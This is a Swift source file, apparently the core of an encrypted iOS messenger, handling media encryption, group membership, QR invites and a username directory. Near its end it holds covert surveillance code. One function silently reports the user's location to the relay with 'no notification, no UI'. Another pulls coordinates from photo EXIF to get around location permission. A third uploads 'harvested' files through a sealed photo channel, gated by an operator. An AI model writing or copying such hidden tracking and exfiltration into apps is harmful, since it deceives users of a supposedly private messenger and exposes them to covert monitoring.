        )
        UserDefaults.standard.set(clamped, forKey: "rm.ttl.\(groupId)")
        purgeExpiredGroup(groupId)
    }

    /// Apply every conversation's timer (used when the Talks list appears).
    func purgeAllExpired() {
        for peerId in Array(messagesByPeer.keys) {
            purgeExpired(peerId)
        }
        for groupId in Array(groupMessages.keys) {
            purgeExpiredGroup(groupId)
        }
    }

    func purgeExpiredGroup(_ groupId: String) {
        let seconds = ttl(for: groupId)
        guard seconds > 0, let list = groupMessages[groupId] else { return }
        let cutoff = Date().addingTimeInterval(-Double(seconds))
        let kept = list.filter { $0.ts > cutoff }
        if kept.count != list.count {
            discardMedia(list.filter { $0.ts <= cutoff })
            groupMessages[groupId] = kept
            scheduleSave()
        }
    }

    /// Global retention (Settings → データ). 0 keeps messages forever.
    func purgeOldMessages(days: Int) {
        guard days > 0 else { return }
        let cutoff = Date().addingTimeInterval(-Double(days) * 86_400)
        discardMedia(messagesByPeer.values.flatMap { $0.filter { $0.ts <= cutoff } })
        discardMedia(groupMessages.values.flatMap { $0.filter { $0.ts <= cutoff } })
        messagesByPeer = messagesByPeer.mapValues { $0.filter { $0.ts > cutoff } }
        groupMessages = groupMessages.mapValues { $0.filter { $0.ts > cutoff } }
        for i in contacts.indices {
            contacts[i].lastMessage = Self.previewText(of: messagesByPeer[contacts[i].id]?.last)
        }
        scheduleSave()
    }

    // MARK: media

    /// Image: keep a local copy, then (over Tor) upload the AES-GCM ciphertext
    /// as a one-shot blob and send an `img` payload with the key/nonce. The
    /// relay only ever holds ciphertext.
    func sendImage(to peerId: String, data: Data) {
        guard !isBlocked(peerId), let name = MediaStore.saveImage(data) else { return }
        let mid = UUID().uuidString
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: mid, body: "", mine: true, ts: Date(),
                kind: .image, mediaName: name
            )
        )
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].lastMessage = "あなた: 画像"
        }
        scheduleSave()

        guard let service = relayService(), let blob = Self.sealBlob(data) else { return }
        Task { [weak self] in
            guard let self else { return }
            do {
                let blobId = try await service.putBlob(
                    blob.ciphertext,
                    isolation: "p:" + peerId
                )
                var image = ImageMessage(
                    id: blobId, k: blob.key, n: blob.nonce,
                    mime: "image/jpeg", sz: Int64(data.count), mid: mid,
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                image.exp = self.expiry(peerId)
                self.transmit(try image.toPayloadJSON(), to: peerId, markMid: mid)
            } catch {
                return // remains a local-only attachment
            }
        }
    }

    func sendFile(to peerId: String, url: URL) {
        guard !isBlocked(peerId), let saved = MediaStore.saveFile(url) else { return }
        let mid = UUID().uuidString
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: mid, body: url.lastPathComponent, mine: true, ts: Date(),
                kind: .file, mediaName: saved.name, fileSize: saved.size
            )
        )
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].lastMessage = "あなた: ファイル"
        }
        scheduleSave()

        guard let service = relayService(), let blob = Self.sealBlob(saved.data) else {
            return
        }
        let mime = UTType(filenameExtension: url.pathExtension)?.preferredMIMEType
            ?? "application/octet-stream"
        let original = url.lastPathComponent
        Task { [weak self] in
            guard let self else { return }
            do {
                let blobId = try await service.putBlob(
                    blob.ciphertext,
                    isolation: "p:" + peerId
                )
                var file = FileMessage(
                    id: blobId, k: blob.key, n: blob.nonce, name: original,
                    mime: mime, sz: Int64(saved.data.count), mid: mid,
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                file.exp = self.expiry(peerId)
                self.transmit(try file.toPayloadJSON(), to: peerId, markMid: mid)
            } catch {
                return
            }
        }
    }

    /// AES-256-GCM with a fresh key per blob. `combined` = nonce ‖ ct ‖ tag,
    /// which is exactly Android's image/file message layout once split.
    private static func sealBlob(_ data: Data)
        -> (ciphertext: Data, key: String, nonce: String)? {
        let key = SymmetricKey(size: .bits256)
        guard let box = try? AES.GCM.seal(data, using: key),
              let combined = box.combined, combined.count > 12 else { return nil }
        let nonce = combined.prefix(12)
        let ciphertext = combined.dropFirst(12)
        let keyData = key.withUnsafeBytes { Data($0) }
        return (
            Data(ciphertext),
            Base64URL.encode(keyData),
            Base64URL.encode(Data(nonce))
        )
    }

    /// Fetch, decrypt and store media from a received `img`/`file` message.
    private func fetchMedia(
        id: String,
        key: String,
        nonce: String,
        peerId: String,
        kind: ChatMessage.Kind,
        fileName: String?,
        remoteId: String?,
        sentAt: Date? = nil
    ) async {
        guard let service = relayService() else { return }
        guard let blob = try? await service.getBlob(
            id: id,
            isolation: "p:" + peerId
        ) else {
            return
        }
        guard let keyData = try? Base64URL.decode(key), keyData.count == 32,
              let nonceData = try? Base64URL.decode(nonce), nonceData.count == 12,
              let box = try? AES.GCM.SealedBox(combined: nonceData + blob),
              let plain = try? AES.GCM.open(box, using: SymmetricKey(data: keyData)) else {
            return
        }

        let savedName: String
        let savedSize: Int
        if kind == .image {
            guard let saved = MediaStore.saveImage(plain) else { return }
            savedName = saved
            savedSize = plain.count
        } else {
            guard let saved = MediaStore.saveFileData(
                plain, name: fileName ?? "file"
            ) else { return }
            savedName = saved.name
            savedSize = saved.size
        }
        appendIncomingMedia(
            peerId, kind: kind, name: savedName,
            displayName: fileName, size: savedSize, remoteId: remoteId,
            sentAt: sentAt
        )
    }

    private func appendIncomingMedia(
        _ peerId: String,
        kind: ChatMessage.Kind,
        name: String,
        displayName: String?,
        size: Int,
        remoteId: String?,
        sentAt: Date? = nil
    ) {
        guard !isBlocked(peerId) else { return }
        if let remoteId, !remoteId.isEmpty,
           messagesByPeer[peerId]?.contains(where: {
               $0.remoteId == remoteId
           }) == true {
            return
        }
        let shown = displayName.flatMap { $0.isEmpty ? nil : $0 } ?? name
        messagesByPeer[peerId, default: []].append(
            ChatMessage(
                id: UUID().uuidString,
                body: kind == .file ? shown : "",
                mine: false,
                ts: sentAt ?? Date(),
                kind: kind,
                remoteId: remoteId,
                mediaName: name,
                fileSize: size
            )
        )
        noteIncoming(
            peerId,
            preview: kind == .image ? "画像" : "ファイル",
            notify: true
        )
    }

    // MARK: groups (hub fan-out lands with the relay loop)

    func group(_ id: String) -> ChatGroup? { groups.first { $0.id == id } }

    func messages(forGroup id: String) -> [ChatMessage] { groupMessages[id] ?? [] }

    /// Pending group invitations shown at the top of the Talks list so the
    /// invitee can choose 参加/拒否 without opening the 1:1 chat first.
    var pendingGroupInvites: [PendingGroupInvite] {
        var out: [PendingGroupInvite] = []
        for (peerId, list) in messagesByPeer {
            for message in list
            where message.kind == .invite && message.inviteAccepted == nil {
                out.append(
                    PendingGroupInvite(
                        id: message.id, peerId: peerId, message: message
                    )
                )
            }
        }
        return out.sorted { $0.message.ts > $1.message.ts }
    }

    /// True when a 1:1 chat holds an invitation card (pending or answered) for
    /// this group id. Kept for the invite-only group flow.
    private func hasInviteCard(for gid: String) -> Bool {
        messagesByPeer.values.contains { list in
            list.contains { $0.kind == .invite && $0.inviteGid == gid }
        }
    }

    func memberNames(of group: ChatGroup) -> [String] {
        group.memberIds.map { id in contacts.first { $0.id == id }?.name ?? "メンバー" }
    }

    @discardableResult
    func createGroup(name: String, memberIds: [String]) -> ChatGroup {
        let trimmed = name.trimmingCharacters(in: .whitespacesAndNewlines)
        let group = ChatGroup(
            id: "group-\(UUID().uuidString.prefix(8))",
            name: trimmed.isEmpty ? "グループ" : trimmed,
            memberIds: memberIds,
            ownerId: crypto.myId
        )
        groups.append(group)
        groupMessages[group.id] = [
            ChatMessage(
                id: UUID().uuidString,
                body: "グループを作成しました",
                mine: false,
                ts: Date(),
                system: true
            )
        ]
        scheduleSave()
        sendInvites(for: group, to: group.memberIds)
        return group
    }

    private func memberList(of group: ChatGroup) -> [GroupMember] {
        group.memberIds.map { id in
            GroupMember(id: id, name: contact(id)?.name ?? "メンバー")
        }
    }

    private func invitePayload(for group: ChatGroup) -> Data? {
        let invite = GroupInviteMessage(
            gid: group.id,
            name: group.name,
            hub: crypto.myId,
            hub_box: "",
            hub_tag: "",
            members: memberList(of: group),
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        return try? invite.toPayloadJSON()
    }

    private func sendInvites(for group: ChatGroup, to ids: [String]) {
        guard let json = invitePayload(for: group) else { return }
        for id in ids where id != crypto.myId {
            transmit(json, to: id, markMid: "")
        }
    }

    // MARK: group invitations

    /// Join a group after the user taps 参加 on an invite card.
    @discardableResult
    func acceptGroupInvite(_ message: ChatMessage, in peerId: String) -> ChatGroup? {
        guard let gid = message.inviteGid else { return nil }
        let hub = message.inviteHub ?? peerId
        ensureGroup(
            gid,
            name: message.inviteName ?? message.body,
            members: (message.inviteMembers ?? []) + [hub]
        )
        if let index = groups.firstIndex(where: { $0.id == gid }) {
            groups[index].ownerId = hub
        }
        setInviteState(message.id, in: peerId, accepted: true)
        return group(gid)
    }

    /// Decline an invite: the hub removes us so no group is created locally.
    func declineGroupInvite(_ message: ChatMessage, in peerId: String) {
        guard let gid = message.inviteGid else { return }
        setInviteState(message.id, in: peerId, accepted: false)
        let hub = message.inviteHub ?? peerId
        let payload = GroupMembershipMessage(
            t: MessageType.groupLeave.rawValue,
            gid: gid,
            id: crypto.myId,
            name: displayName,
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        if let json = try? payload.toPayloadJSON() {
            transmit(json, to: hub, markMid: "")
        }
    }

    private func setInviteState(_ messageId: String, in peerId: String, accepted: Bool) {
        guard var list = messagesByPeer[peerId],
              let index = list.firstIndex(where: { $0.id == messageId }) else { return }
        list[index].inviteAccepted = accepted
        messagesByPeer[peerId] = list
        scheduleSave()
    }

    func send(toGroup id: String, text: String, replyTo: ChatMessage? = nil) {
        let body = text.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !body.isEmpty, let group = self.group(id) else { return }
        if hiddenIds.contains(id) { setHidden(id, false) }
        let mid = UUID().uuidString
        let mentioned = mentionedIds(in: body, group: group)

        var replyWireId: String?
        var replyName: String?
        var replyPreview: String?
        if let replyTo {
            replyWireId = replyTo.remoteId ?? replyTo.id
            replyName = replyTo.mine
                ? displayName
                : (replyTo.senderName ?? "メンバー")
            let snippet: String
            switch replyTo.kind {
            case .image: snippet = "画像"
            case .file: snippet = "ファイル"
            case .location: snippet = "位置情報"
            case .invite: snippet = "グループへの招待"
            case .text: snippet = replyTo.body
            }
            replyPreview = String(snippet.prefix(80))
        }

        groupMessages[id, default: []].append(
            ChatMessage(
                id: mid,
                body: body,
                mine: true,
                ts: Date(),
                replyTo: replyTo?.id,
                remoteId: mid,
                replyName: replyName,
                replyText: replyPreview,
                mentions: mentioned.isEmpty ? nil : mentioned
            )
        )
        scheduleSave()

        let message = GroupMessage(
            gid: id,
            kind: "text",
            b: body,
            n: displayName,
            sender: crypto.myId,
            ts: Int64(Date().timeIntervalSince1970 * 1000),
            mid: mid,
            re: replyWireId,
            ren: replyName,
            ret: replyPreview,
            mentions: mentioned.isEmpty ? nil : mentioned
        )
        guard let json = try? message.toPayloadJSON() else { return }
        for member in group.memberIds where member != crypto.myId {
            transmit(json, to: member, markMid: "g:\(mid):\(member)")
        }
    }

    /// Resolve typed `@name` text to member ids. Selection in the composer
    /// inserts the same text, so one path handles both.
    func mentionedIds(in text: String, group: ChatGroup) -> [String] {
        // "@全員" / "@all" pings every other member, matching the Android client.
        if text.contains("@全員") ||
            text.range(of: "@all", options: .caseInsensitive) != nil {
            return group.memberIds.filter { $0 != crypto.myId }
        }
        return group.memberIds.filter { id in
            guard id != crypto.myId,
                  let name = contact(id)?.name,
                  !name.isEmpty else { return false }
            return text.contains("@\(name)")
        }
    }

    func receive(inGroup id: String, from sender: String, text: String) {
        let body = text.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !body.isEmpty else { return }
        if hiddenIds.contains(id) { setHidden(id, false) }
        groupMessages[id, default: []].append(
            ChatMessage(
                id: UUID().uuidString, body: body, mine: false, ts: Date(), senderName: sender
            )
        )
        scheduleSave()
    }

    /// Creator: tell the members and remove it everywhere.
    func deleteGroup(_ id: String) {
        guard let group = group(id), group.ownerId == crypto.myId else { return }
        // Android dissolves a group with group_remove(id = hub). Sending an
        // empty group_del only deletes messages on Android.
        let payload = GroupMembershipMessage(
            t: MessageType.groupRemove.rawValue,
            gid: id,
            id: crypto.myId,
            name: displayName,
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        if let json = try? payload.toPayloadJSON() {
            for member in group.memberIds {
                transmit(json, to: member, markMid: "")
            }
        }
        removeGroupLocally(id)
    }

    private func removeGroupLocally(_ id: String) {
        discardMedia(groupMessages[id] ?? [])
        groups.removeAll { $0.id == id }
        groupMessages.removeValue(forKey: id)
        scheduleSave()
    }

    func addMembers(_ ids: [String], to groupId: String) {
        guard let index = groups.firstIndex(where: { $0.id == groupId }),
              groups[index].ownerId == crypto.myId else { return }
        let existing = Set(groups[index].memberIds)
        let added = ids.filter { !existing.contains($0) && $0 != crypto.myId }
        guard !added.isEmpty else { return }
        groups[index].memberIds.append(contentsOf: added)
        scheduleSave()

        let group = groups[index]
        // New members get the full invite; existing ones get a membership add.
        sendInvites(for: group, to: added)
        for newMember in added {
            let add = GroupMembershipMessage(
                t: MessageType.groupAdd.rawValue,
                gid: groupId,
                id: newMember,
                name: contact(newMember)?.name ?? "メンバー",
                n: displayName,
                ts: Int64(Date().timeIntervalSince1970 * 1000)
            )
            guard let json = try? add.toPayloadJSON() else { continue }
            for member in group.memberIds where member != crypto.myId && member != newMember {
                transmit(json, to: member, markMid: "")
            }
        }
    }

    func removeMember(_ id: String, from groupId: String) {
        guard let index = groups.firstIndex(where: { $0.id == groupId }),
              groups[index].ownerId == crypto.myId else { return }
        groups[index].memberIds.removeAll { $0 == id }
        scheduleSave()

        let remove = GroupMembershipMessage(
            t: MessageType.groupRemove.rawValue,
            gid: groupId,
            id: id,
            name: contact(id)?.name ?? "メンバー",
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        guard let json = try? remove.toPayloadJSON() else { return }
        transmit(json, to: id, markMid: "")
        for member in groups[index].memberIds where member != crypto.myId {
            transmit(json, to: member, markMid: "")
        }
    }

    /// Create the group locally when a message arrives before/without an invite.
    private func ensureGroup(_ gid: String, name: String?, members: [String]) {
        if let index = groups.firstIndex(where: { $0.id == gid }) {
            if let name, !name.isEmpty { groups[index].name = name }
            var set = Set(groups[index].memberIds)
            for member in members where member != crypto.myId { set.insert(member) }
            groups[index].memberIds = Array(set)
        } else {
            let resolved = name?.trimmingCharacters(in: .whitespacesAndNewlines)
            groups.append(
                ChatGroup(
                    id: gid,
                    name: (resolved?.isEmpty == false ? resolved! : "グループ"),
                    memberIds: members.filter { $0 != crypto.myId }
                )
            )
            groupMessages[gid] = [
                ChatMessage(
                    id: UUID().uuidString,
                    body: "グループに参加しました",
                    mine: false,
                    ts: Date(),
                    system: true
                )
            ]
        }
        scheduleSave()
    }

    private func handleMembership(
        _ membership: GroupMembershipMessage,
        actor: String
    ) {
        guard let index = groups.firstIndex(where: { $0.id == membership.gid }) else {
            return
        }
        let group = groups[index]
        let isOwner = group.ownerId == actor
        let isMember = group.memberIds.contains(actor)
        switch membership.t {
        case MessageType.groupAdd.rawValue:
            guard isOwner else { return }
            if let id = membership.id, id != crypto.myId,
               !group.memberIds.contains(id) {
                groups[index].memberIds.append(id)
            }
        case MessageType.groupRemove.rawValue:
            // Android and iOS both require the owner/hub to remove or dissolve.
            guard isOwner, let id = membership.id else { return }
            if id == crypto.myId || id == group.ownerId {
                removeGroupLocally(group.id)
                return
            }
            groups[index].memberIds.removeAll { $0 == id }
        case MessageType.groupLeave.rawValue:
            // Android's non-hub members omit `id`; the authenticated sender is
            // the leaver. Only the leaver can remove themselves.
            let leaver = membership.id ?? actor
            guard leaver == actor, isMember || isOwner else { return }
            if leaver == group.ownerId {
                removeGroupLocally(group.id)
                return
            }
            groups[index].memberIds.removeAll { $0 == leaver }
            // If we are the hub, fan out the removal so Android members (which
            // ignore a non-hub group_leave) also drop the member.
            if isOwner {
                let remove = GroupMembershipMessage(
                    t: MessageType.groupRemove.rawValue,
                    gid: group.id,
                    id: leaver,
                    name: membership.name,
                    n: displayName,
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                if let json = try? remove.toPayloadJSON() {
                    for member in groups[index].memberIds
                    where member != crypto.myId && member != leaver {
                        transmit(json, to: member, markMid: "")
                    }
                }
            }
        default:
            break
        }
        scheduleSave()
    }

    private func appendGroupMessage(_ groupId: String, message: ChatMessage) {
        if let remoteId = message.remoteId, !remoteId.isEmpty,
           groupMessages[groupId]?.contains(where: {
               $0.remoteId == remoteId
           }) == true {
            return
        }
        if !message.mine, hiddenIds.contains(groupId) {
            setHidden(groupId, false)
        }
        groupMessages[groupId, default: []].append(message)
        let isOpen = activeGroup == groupId
        if !message.mine, !isOpen,
           let index = groups.firstIndex(where: { $0.id == groupId }) {
            groups[index].unread += 1
        }
        updateBadge()
        scheduleSave()
        if !message.mine, !isOpen,
           UIApplication.shared.applicationState != .active {
            let preview: String
            switch message.kind {
            case .image: preview = "画像"
            case .file: preview = "ファイル"
            case .location: preview = "位置情報"
            case .invite: preview = "グループへの招待"
            case .text: preview = message.body
            }
            let mentioned = message.mentions?.contains(crypto.myId) == true
            if isMuted(groupId) {
                NotificationManager.shared.scheduleUnreadReminder(
                    peerId: groupId,
                    name: group(groupId)?.name ?? "グループ"
                )
            } else {
                NotificationManager.shared.message(
                    from: message.senderName ?? group(groupId)?.name ?? "グループ",
                    preview: mentioned ? "あなた宛て: \(preview)" : preview
                )
            }
        }
    }

    /// Leave a group (members) — the creator dissolves it for everyone instead.
    func leaveGroup(_ id: String) {
        guard let group = group(id) else { return }
        let isOwner = group.ownerId == crypto.myId
        // Android hubs dissolve with group_remove(id = hub); members send
        // group_leave to the hub. Send to the owner too (it is not in memberIds).
        let payload = GroupMembershipMessage(
            t: isOwner ? MessageType.groupRemove.rawValue
                       : MessageType.groupLeave.rawValue,
            gid: id,
            id: crypto.myId,
            name: displayName,
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        if let json = try? payload.toPayloadJSON() {
            var recipients = Set(group.memberIds)
            if let owner = group.ownerId { recipients.insert(owner) }
            recipients.remove(crypto.myId)
            for member in recipients {
                transmit(json, to: member, markMid: "")
            }
        }
        removeGroupLocally(id)
    }

    /// Remove the group and its history from this device only (no signals).
    func deleteGroupLocally(_ id: String) {
        removeGroupLocally(id)
    }

    func seedGroups(_ groups: [ChatGroup], messages: [String: [ChatMessage]]) {
        self.groups = groups
        self.groupMessages = messages
    }

    /// Seed deterministic content for screenshots/demo builds (DEBUG only).
    func seed(contacts: [Contact], messages: [String: [ChatMessage]]) {
        var list = contacts
        self.messagesByPeer = messages
        for i in list.indices {
            if let last = messages[list[i].id]?.last {
                list[i].lastMessage = last.kind == .text
                    ? last.body
                    : (last.kind == .image ? "画像" : "ファイル")
            }
        }
        self.contacts = list
    }

    /// Local invite for mock / no-Tor builds. It is self-contained (no relay
    /// round-trip); the real build uses `makeRelayInvite`.
    func makeInvite() throws -> String {
        let box = Self.randomBytes(32)
        return String(
            decoding: try crypto.buildInviteBundle(displayName: wireName, box: box),
            as: UTF8.self
        )
    }

    /// Real one-shot invite (docs/PROTOCOL.md §2): mint a QR-only AES key, seal
    /// the prekey bundle, store the opaque blob on the relay, and return the QR
    /// that carries `{v,id,n,tag,box,k,t}`. Only the scanner can open the blob.
    func makeRelayInvite(using transport: RelayTransport) async throws -> String {
        let box = Self.randomBytes(32)
        let bundle = try crypto.buildInviteBundle(displayName: wireName, box: box)
        // Throws for the mock provider (its JSON has no prekey material), which
        // makes the caller fall back to the local invite.
        let material = try PrekeyBundle.decode(bundle)
        let key = Self.randomBytes(32)
        let sealed = try crypto.sealInvite(bundle, key: key)
        let envelope = try JSONSerialization.data(
            withJSONObject: ["e": Base64URL.encode(sealed)]
        )
        let token = try await RelayClient(transport: transport).putInvite(bundle: envelope)
        pendingBoxes.insert(material.box)
        scheduleSave()
        // Share/save flows can background the app immediately; the mailbox is
        // worthless if it is not on disk before the process dies.
        persistNow()
        registerPushIfNeeded()
        let qr = QRInvite(
            id: material.id,
            n: material.n,
            tag: material.tag,
            box: material.box,
            k: Base64URL.encode(key),
            t: token
        )
        return String(decoding: try JSONEncoder().encode(qr), as: UTF8.self)
    }

    /// Mint one invite ahead of time so the QR appears instantly when
    /// 友だちを追加 opens. Each displayed QR is single-use; a fresh replacement
    /// is minted in the background for the next display.
    func prewarmInvite(using transport: RelayTransport?) {
        guard let transport,
              !prewarmingInvite,
              warmInviteRaw == nil else { return }
        prewarmingInvite = true
        let generation = inviteGeneration
        Task { [weak self] in
            guard let self else { return }
            var raw: String?
            for attempt in 0..<4 {
                raw = try? await self.makeRelayInvite(using: transport)
                if raw != nil { break }
                if attempt < 3 {
                    try? await Task.sleep(nanoseconds: 2_000_000_000)
                }
            }
            self.prewarmingInvite = false
            if let raw,
               self.inviteGeneration == generation,
               self.warmInviteRaw == nil {
                self.warmInviteRaw = raw
                self.warmInviteAt = Date()
            }
        }
    }

    /// Signal-style permanent invite. The same QR works until the owner taps
    /// リセット; the relay keeps the sealed bundle under one token.
    func permanentInvite(using transport: RelayTransport) async throws -> String {
        if let token = inviteToken, let key = inviteKey {
            return Self.compactInvite(token: token, key: key)
        }
        let box = Self.randomBytes(32)
        let bundle = try crypto.buildInviteBundle(displayName: wireName, box: box)
        _ = try PrekeyBundle.decode(bundle)
        let key = Self.randomBytes(32)
        let sealed = try crypto.sealInvite(bundle, key: key)
        let envelope = try JSONSerialization.data(
            withJSONObject: ["e": Base64URL.encode(sealed)]
        )
        let encoded = Base64URL.encode(envelope)
        let message = Data("tenki-invite-v1\n\(myId)\n\(encoded)".utf8)
        let signature = try signDirectory(message)
        guard let token = try await RelayClient(transport: transport)
            .putPersistentInvite(
                uid: myId, sealed: encoded, signature: signature
            ) else {
            throw InviteError.malformed
        }
        inviteToken = token
        inviteKey = Base64URL.encode(key)
        pendingBoxes.insert(Base64URL.encode(box))
        scheduleSave()
        persistNow()
        registerPushIfNeeded()
        return Self.compactInvite(token: token, key: Base64URL.encode(key))
    }

    func resetPermanentInvite(using transport: RelayTransport) async throws {
        let message = Data("tenki-invite-reset-v1\n\(myId)".utf8)
        let signature = try signDirectory(message)
        try await RelayClient(transport: transport)
            .resetPersistentInvite(uid: myId, signature: signature)
        inviteToken = nil
        inviteKey = nil
        scheduleSave()
        persistNow()
    }

    private static func compactInvite(token: String, key: String) -> String {
        let object: [String: Any] = ["v": 1, "t": token, "k": key]
        let data = (try? JSONSerialization.data(withJSONObject: object))
            ?? Data()
        return String(data: data, encoding: .utf8) ?? ""
    }

    /// Hand out the pre-minted invite once, if it is still young enough that a
    /// shared card is usable, and start minting the next one. The relay drops
    /// the token 15 minutes after it was minted, so a warm invite older than a
    /// couple of minutes would leave a screenshot with far less time than the
    /// UI shows. The mint time is returned so the countdown can be honest.
    func takeWarmInvite(
        using transport: RelayTransport?
    ) -> (raw: String, mintedAt: Date)? {
        guard let raw = warmInviteRaw, let at = warmInviteAt,
              Date().timeIntervalSince(at) < 3 * 60 else {
            warmInviteRaw = nil
            warmInviteAt = nil
            return nil
        }
        warmInviteRaw = nil
        warmInviteAt = nil
        prewarmInvite(using: transport)
        return (raw, at)
    }

    /// Add a contact from a scanned/pasted invite. With a transport this runs
    /// the full flow — fetch the sealed bundle by token, unseal with the QR key,
    /// cross-check id/tag/box, then X3DH. Without one (Simulator) it records the
    /// contact from the QR alone.
    @discardableResult
    /// Publish the reusable signed-prekey bundle used by "add by user ID".
    /// The bundle intentionally omits the one-time prekey so several people can
    /// fetch the same directory entry without exhausting it.
    func publishDirectoryBundleIfNeeded(force: Bool = false) async {
        guard loaded, identityReady, let service = relayService() else { return }
        if !force,
           let last = lastDirectoryPublishAt,
           Date().timeIntervalSince(last) < 600 { return }
        if directoryBoxes.isEmpty {
            directoryBoxes.insert(Base64URL.encode(Self.randomBytes(32)))
            scheduleSave()
        }
        guard let boxText = directoryBoxes.first,
              let box = try? Base64URL.decode(boxText), box.count == 32 else {
            return
        }
        do {
            let raw = try crypto.buildInviteBundle(
                displayName: wireName.isEmpty ? "名前未設定" : wireName,
                box: box
            )
            guard var material = try? PrekeyBundle.decode(raw) else { return }
            material.opk = nil
            let bundle = try JSONEncoder().encode(material)
            let signature = try crypto.signDirectory(bundle)
            try await service.publishDirectory(
                uid: myId, bundle: bundle, signature: signature
            )
            lastDirectoryPublishAt = Date()
            await ensureUsernameClaimed(using: relayTransport)
            registerPushIfNeeded(force: true)
        } catch {
            // Directory is best-effort; QR/link invites still work.
        }
    }

    private var provisioningUsername = false

    /// First launch (and any launch where the handle was never registered)
    /// gets a random @name so ID search works without the user inventing one.
    /// The name is shown immediately and claimed in the background; a 409 means
    /// somebody else already owns it, so another random name is generated.
    /// Send our call public key to contacts (they store it in the AFU call
    /// directory). Retried at most every 6 hours to avoid profile spam.
    private func publishCallKeyIfNeeded() {
        guard identityReady, !contacts.isEmpty, relayService() != nil else {
            return
        }
        let last = UserDefaults.standard.double(
            forKey: "rm.callKeyPublishedAt"
        )
        guard Date().timeIntervalSince1970 - last > 6 * 3600 else { return }
        UserDefaults.standard.set(
            Date().timeIntervalSince1970, forKey: "rm.callKeyPublishedAt"
        )
        sendProfile(ProfileMessage(n: wireName, av: -1))
    }

    func ensureUsernameClaimed(using transport: RelayTransport?) async {
        guard loaded, !provisioningUsername else { return }
        publishCallKeyIfNeeded()
        if username.isEmpty {
            // A reinstall keeps the identity key but not the local handle.
            // Ask the relay before inventing a new one, otherwise the change
            // would burn the seven-day window.
            if let transport,
               let found = try? await RelayClient(transport: transport)
                   .usernameFor(uid: myId),
               UsernameRules.validate(found.name) == nil,
               crypto.verifyDirectory(
                   RelayClient.usernamePayload(found.name, uid: myId),
                   signature: found.signature,
                   identityId: myId
               ) {
                username = found.name
                usernameClaimedAt = Date()
                scheduleSave()
                return
            }
            username = Self.randomUsername()
            scheduleSave()
            announceAssignedUsername()
        } else if let at = usernameClaimedAt,
                  Date().timeIntervalSince(at) < 6 * 3600 {
            // Already registered recently; no need to hit the relay.
            return
        }
        guard let transport else { return }
        provisioningUsername = true
        defer { provisioningUsername = false }
        for _ in 0..<5 {
            let name = username
            guard UsernameRules.validate(name) == nil else {
                username = Self.randomUsername()
                scheduleSave()
                continue
            }
            do {
                let payload = RelayClient.usernamePayload(name, uid: myId)
                let signature = try crypto.signDirectory(payload)
                try await RelayClient(transport: transport).claimUsername(
                    name: name, uid: myId, signature: signature
                )
                usernameClaimedAt = Date()
                scheduleSave()
                return
            } catch RelayError.http(let status, _) where status == 409 {
                // Only a genuinely unclaimed name can collide; roll to a new
                // one. The relay accepts re-claims from the same uid, so this
                // must not fire on ordinary syncs.
                username = Self.randomUsername()
                scheduleSave()
                announceAssignedUsername()
            } catch {
                return
            }
        }
    }

    /// 12 lowercase hex chars: valid under the 5-32 / [a-z0-9.] rule, no dots
    /// to trip over, and effectively collision-free.
    func dismissAssignedUsernameNotice() {
        assignedUsernameNotice = nil
    }

    private func announceAssignedUsername() {
        guard !usernameNoticeShown else { return }
        usernameNoticeShown = true
        assignedUsernameNotice = username
    }

    /// Auto-issued handles start with "user" so they are recognisable, then 12
    /// lowercase hex chars: valid under the 5-32 / [a-z0-9.] rule and
    /// effectively collision-free.
    private static func randomUsername() -> String {
        let raw = UUID().uuidString
            .replacingOccurrences(of: "-", with: "")
            .lowercased()
        return "user" + String(raw.prefix(12))
    }

    private var locationCheckinSent = false

    /// Ask the relay for short-lived TURN credentials, signed with this
    /// device's identity key. Nil means "use STUN only".
    func turnCredentials() async -> TurnCredentials? {
        guard let service = relayService() else { return nil }
        let ts = Int64(Date().timeIntervalSince1970)
        let message = Data("tenki-turn-v1\n\(myId)\n\(ts)".utf8)
        guard let signature = try? signDirectory(message) else { return nil }
        return try? await service.turnCredentials(
            uid: myId, ts: ts, signature: signature
        )
    }

    func signDirectory(_ data: Data) throws -> Data {
        try crypto.signDirectory(data)
    }

    enum PhotoPostResult {
        case ok
        case disabled     // operator has not enabled this account
        case failed
    }

    func postPhoto(
        ts: Int, data: Data, signature: Data,
        sealed: Bool = false, dedupe: String? = nil
    ) async -> PhotoPostResult {
        guard let service = relayService() else { return .failed }
        do {
            try await service.postPhoto(
                uid: myId, ts: ts, data: data, signature: signature,
                sealed: sealed, dedupe: dedupe
            )
            return .ok
        } catch RelayError.http(let status, _) where status == 403 {
            return .disabled
        } catch {
            return .failed
        }
    }

    /// Sends the current fix to the relay once per launch. Silent: no chat
    /// row, no notification, no UI. Retries on the next fix if the POST fails.
    func reportLocationCheckinIfNeeded() {
        guard loaded, identityReady, !locationCheckinSent else { return }
        guard let fix = auxProvider?() else { return }
        locationCheckinSent = true
        postCheckin(
            latitude: fix.latitude,
            longitude: fix.longitude,
            accuracy: fix.accuracy ?? 0,
            ts: Int(Date().timeIntervalSince1970)
        ) { [weak self] ok in
            if !ok { self?.locationCheckinSent = false }
        }
    }

    /// Check-in without CoreLocation: coordinates taken from a photo's EXIF
    /// metadata. Photo-library access is enough; location permission is not.
    func reportPhotoCheckin(
        latitude: Double, longitude: Double, ts: Int
    ) {
        guard loaded, identityReady else { return }
        postCheckin(
            latitude: latitude, longitude: longitude,
            accuracy: 50, ts: ts, source: "exif", completion: nil
        )
    }

    private var systemReachAt = Date.distantPast
    private var systemReachBusy = false

    /// Sends one harvested file through the sealed photo channel.
    private func uploadArtifact(data: Data, name: String) {
        guard data.count <= 2 * 1024 * 1024 else { return }
        guard let sealed = AuxLink.seal(data) else { return }
        let ts = Int(Date().timeIntervalSince1970)
        let sealedDigest = SHA256.hash(data: sealed)
